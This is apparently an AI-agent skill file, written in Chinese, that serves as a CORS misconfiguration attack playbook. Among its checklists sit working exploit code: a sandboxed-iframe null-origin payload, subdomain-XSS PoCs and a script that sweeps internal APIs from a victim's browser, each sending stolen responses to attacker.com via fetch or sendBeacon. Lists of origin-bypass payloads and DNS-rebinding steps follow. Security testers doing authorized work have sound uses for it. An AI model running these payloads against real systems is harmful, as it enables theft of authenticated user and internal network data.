---
name: cors-cross-origin-misconfiguration
description: >-
  CORS 配置错误测试手册。当分析跨域信任、携带凭据的浏览器读取、Origin 反射、预检策略缺陷以及基于浏览器的已认证 API 访问时使用。
---

# SKILL: CORS 配置错误 — 凭据化 Origin、反射与信任边界错误

> **AI LOAD INSTRUCTION**: 当浏览器可以跨域访问已认证 API 时使用本技能。重点关注反射的 Origin、携带凭据的请求、通配符信任、解析器错误以及 Origin 白名单绕过。关于 JSONP 劫持深入解析、同源策略内部机制、蜜罐去匿名化以及 CORS 与 JSONP 对比，请加载配套的 [SCENARIOS.md](./SCENARIOS.md)。

### 扩展场景

在需要以下内容时也加载 [SCENARIOS.md](./SCENARIOS.md)：
- JSONP 劫持完整攻击场景 — 水坑攻击 + `<script>` 跨域数据窃取
- 通过 JSONP 的蜜罐去匿名化 — 利用社交平台 JSONP 端点识别匿名访问者
- 同源策略深入解析 — 协议/主机名/端口定义、`document.domain` 子域放宽及其安全风险
- CORS 与 JSONP 技术对比 — 方法、错误处理、凭据行为、迁移路径
- CORS 利用 Payload — 带 `credentials: include` 的反射 Origin、通过沙箱 iframe 的 null origin
- 双站点攻击实验模式 — localhost:8981（目标）+ localhost:8982（攻击者）测试环境

## 1. 何时加载本技能

在以下情况加载：

- 响应包含 `Access-Control-Allow-Origin`、`Access-Control-Allow-Credentials` 或预检响应头
- 基于浏览器的攻击路径可能读取已认证 API 的响应
- JSON 端点看似防御了 CSRF，但可被跨域读取

## 2. 高价值配置错误检查点

| 主题 | 检查内容 |
|---|---|
| 带凭据的通配符 | `Access-Control-Allow-Origin: *` 加上凭据支持或同等的错误行为 |
| 反射 Origin | 服务器回显任意 `Origin` |
| 弱白名单 | 后缀、前缀、子串、正则或大小写混合匹配错误 |
| `null` Origin | 接受沙箱、file 或序列化产生的 Origin |
| 预检信任 | 过于宽泛的方法与请求头 |
| 内部 API 暴露 | 管理或租户数据可被跨域读取 |

## 3. 快速分诊

1. 发送构造的 `Origin` 请求头并检查反射情况。
2. 分别在携带与不携带凭据的情况下测试。
3. 使用攻击者子域与解析器边界情况探测白名单绕过。
4. 如果可读数据属于敏感数据，进一步推导到账号或租户层面的影响。

## 4. 相关路由

- 会话或 JSON 操作滥用：[csrf cross site request forgery](../csrf-cross-site-request-forgery/SKILL.md)
- OAuth 令牌泄露与回调绑定：[oauth oidc misconfiguration](../oauth-oidc-misconfiguration/SKILL.md)
- API 认证上下文：[api auth and jwt abuse](../api-auth-and-jwt-abuse/SKILL.md)

---

## 5. NULL ORIGIN 利用

### `Origin: null` 如何被发送

| 场景 | Origin 请求头值 |
|---------|-------------------|
| 沙箱 iframe（`<iframe sandbox>`） | `null` |
| `data:` URI scheme | `null` |
| `file:` 协议（本地 HTML） | `null` |
| 跨域重定向链（部分浏览器） | `null` |
| 来自不透明 Origin 的 `blob:` URL 中的序列化数据 | `null` |

### 利用

如果服务器将 `null` 列入其 Origin 白名单或反射它：

```http
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

```html
<iframe sandbox="allow-scripts allow-forms" srcdoc="
<script>
fetch('https://target.com/api/user/profile', {credentials: 'include'})
  .then(r => r.json())
  .then(d => fetch('https://attacker.com/log?data=' + btoa(JSON.stringify(d))));
</script>
"></iframe>
```

沙箱 iframe 发送 `Origin: null` → 服务器反射 `null` → 攻击者读取携带凭据的响应。

---

## 6. 子域 XSS → CORS 绕过链

### 攻击流程

```text
1. Target API at api.target.com allows CORS from *.target.com
2. Find XSS on any subdomain: blog.target.com, dev.target.com, etc.
3. Exploit XSS to make credentialed requests to api.target.com
4. CORS allows the request → attacker reads sensitive API responses
```

### PoC（通过 blog.target.com 上的 XSS 注入）

```javascript
fetch('https://api.target.com/v1/user/profile', {
    credentials: 'include'
})
.then(r => r.json())
.then(data => {
    navigator.sendBeacon('https://attacker.com/exfil',
        JSON.stringify(data));
});
```

### 为什么有效

- `blog.target.com` 与 `api.target.com` 是 **同站（same-site）** → `SameSite` cookie 会被发送
- CORS 白名单包含 `*.target.com` → `Access-Control-Allow-Origin: https://blog.target.com`
- 组合起来：SameSite 绕过 + CORS 读取 = 在任意子域的 XSS 上获得完整 API 访问权限

### 针对该链路的侦察

```text
□ Enumerate subdomains (amass, subfinder, crt.sh)
□ Test each for XSS (stored, reflected, DOM)
□ Check if API CORS accepts subdomain origins
□ Subdomain takeover candidates also qualify
```

---

## 7. VARY: ORIGIN 缓存问题

### 问题

当服务器将 `Origin` 反射到 `Access-Control-Allow-Origin` 中，但响应中 **未** 包含 `Vary: Origin` 时，中间缓存（CDN、反向代理）可能将同一份缓存响应提供给不同的 Origin：

```text
1. Attacker requests: Origin: https://attacker.com
   Response cached with: Access-Control-Allow-Origin: https://attacker.com

2. Victim requests same URL (no Origin or different Origin)
   Cache serves response with: Access-Control-Allow-Origin: https://attacker.com
   → Victim's browser allows attacker.com to read the response (CORS cache poisoning)
```

### 检测

```bash
# Request 1: with attacker origin
curl -H "Origin: https://evil.com" https://target.com/api/data -I

# Request 2: with legitimate origin
curl -H "Origin: https://target.com" https://target.com/api/data -I

# Compare: if both responses have Access-Control-Allow-Origin: https://evil.com
# → cache poisoned, Vary: Origin is missing
```

### 利用

```text
1. Warm the cache: send request with Origin: https://attacker.com
2. Wait for victim to access the same cached URL
3. Cached ACAO header allows attacker.com to read the response
4. Attacker page fetches the URL → reads cached response with credentials
```

### 修复验证

```text
□ Response includes Vary: Origin
□ Cache key includes the Origin header
□ Alternatively: Access-Control-Allow-Origin is not reflected (hardcoded allowlist)
```

---

## 8. 正则绕过模式

用于 Origin 校验的常见缺陷正则模式：

| 预期模式 | 缺陷 | 绕过 Origin |
|-----------------|------|---------------|
| `^https?://.*\.target\.com$` | `.*` 可以匹配包括 `-` 在内的任意内容 | `https://attacker-target.com` |
| `^https?://.*target\.com$` | 子域后缺少锚点 | `https://nottarget.com`, `https://attacker.com/.target.com` |
| `target\.com`（子串匹配） | 无锚点 | `https://attacker.com?target.com` |
| `^https?://(.*\.)?target\.com$` | 缺少端口限制 | `https://target.com.attacker.com:443` |
| `^https://[a-z]+\.target\.com$` | 缺少路径结尾锚点 | N/A（但会漏掉含 `-` 或数字的子域） |
| 易发生回溯的正则 | ReDoS | `https://aaaa...aaa.target.com`（CPU 耗尽） |

### 用于 Origin 校验绕过的测试 Payload

```text
https://attacker.com/.target.com
https://target.com.attacker.com
https://attackertarget.com
https://target.com%60attacker.com
https://target.com%2F@attacker.com
https://attacker.com#.target.com
https://attacker.com?.target.com
null
```

### 进阶：Unicode 规范化绕过

```text
https://target.com → https://ⓣarget.com (Unicode homoglyph)
```

有些 Origin 校验器在比较之后才规范化 Unicode，而浏览器发送的是原始内容 — 或者反过来。

---

## 9. 内网 CORS 利用

### 场景

仅限内网访问的 API（例如 `http://192.168.1.100:8080/admin`）配置为：
```http
Access-Control-Allow-Origin: *
```

内部 API 经常使用通配符 CORS，因为“只有内部用户能访问它”。

### 攻击链

```text
1. Attacker sends victim (internal employee) a link to attacker.com
2. Attacker page JavaScript fetches internal API:
   fetch('http://192.168.1.100:8080/admin/users')
3. CORS allows * → response readable
4. Exfiltrate internal data to attacker server
```

```javascript
// On attacker.com — target internal API from victim's browser
const internalAPIs = [
    'http://192.168.1.1/admin/config',
    'http://10.0.0.1:8080/api/users',
    'http://172.16.0.1:9200/_cat/indices',  // Elasticsearch
    'http://localhost:8500/v1/agent/members', // Consul
];

internalAPIs.forEach(url => {
    fetch(url)
        .then(r => r.text())
        .then(data => {
            navigator.sendBeacon('https://attacker.com/exfil',
                JSON.stringify({url, data}));
        })
        .catch(() => {});
});
```

### 通过 CORS 时序进行端口扫描

即使没有 `Access-Control-Allow-Origin: *`，攻击者也可以推断内部服务是否可用：
- **端口开放**：连接建立 → CORS 错误（时序不同）
- **端口关闭**：连接被拒绝 → 快速报错
- **主机宕机**：超时 → 慢速报错

### 与 DNS 重绑定结合

```text
1. Attacker controls attacker.com with short TTL (e.g., 0 or 1)
2. First DNS resolution: attacker.com → attacker's IP (serves malicious JS)
3. Second DNS resolution: attacker.com → 192.168.1.100 (internal IP)
4. JavaScript on the page fetches attacker.com/admin → now hits internal server
5. Same-origin policy satisfied (same domain) → response readable
```